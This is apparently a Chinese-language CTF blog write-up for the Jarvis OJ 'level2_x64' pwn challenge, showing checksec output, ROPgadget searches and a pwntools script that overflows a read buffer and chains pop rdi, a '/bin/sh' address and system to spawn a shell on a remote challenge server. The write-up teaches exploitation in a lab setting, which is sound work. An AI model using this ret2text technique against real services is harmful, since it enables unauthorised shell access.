---
title: pwn解题-jarvisoj_level2_x64
date: 2026-12-02 19:05:21
updated: 2026-12-07 11:29:38
description: Jarvis OJ 的 64 位栈溢出：程序里就有 system，静态编译进了 /bin/sh 字符串，用 pop rdi; ret 把参数塞进 rdi，再 ret 对齐栈，最后跳 system 拿 shell。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2text
  - 函数传参
---

文件：

```text
ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32,
BuildID[sha1]=17f0f0026ee70f2e0c8c600edcbe06862a9845bd, not stripped
```

checksec：

```text
RELRO           ：  No RELRO
Stack Canary    ：  No Canary Found
NX              ：  NX enabled
PIE             ：  PIE Disabled
Symbols         ：  67 symbols
SafeStack       ：  No SafeStack Found
```

反编译：

main 函数

![alt text](/images/posts/jarvisoj_level2_x64/image.png)

vulnerable_function 函数

![alt text](/images/posts/jarvisoj_level2_x64/image-1.png)

发现是一个栈溢出类型的。危险函数是 read

```bash
strings chall | grep '/bin/sh'
```

发现 /bin/sh

思路有了

找 gadget 的命令

```bash
ROPgadget --binary chall | grep 'pop rdi'
```

```text
0x00000000004006b3 : pop rdi ; ret
```

```bash
ROPgadget --binary chall | grep 'ret$'
```

```text
0x00000000004004a1 : ret
```

![alt text](/images/posts/jarvisoj_level2_x64/image-3.png)

找字符串的命令

```bash
ROPgadget --binary chall --string '/bin/sh'
```

```text
0x0000000000600a90 : /bin/sh
```

system 的地址在 ghidra 里直接可以看

![alt text](/images/posts/jarvisoj_level2_x64/image-2.png)

0x4004c0

写命令也可以：

```bash
objdump -d chall | grep '<system@plt>'
```

写 exploit：

```python
from pwn import *
p = remote("3b5fe62be0af9ba3ca5a26cc.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="3b5fe62be0af9ba3ca5a26cc.tcp-ctf2.dasctf.com")

payload  = b'A'*136
payload += p64(0x4006b3)  # pop rdi; ret
payload += p64(0x600a90)  # rdi = "/bin/sh"
payload += p64(0x4004a1)  # ret，满足 system 的栈对齐要求
payload += p64(0x4004c0)  # system("/bin/sh")

p.sendline(payload)
p.interactive()
```
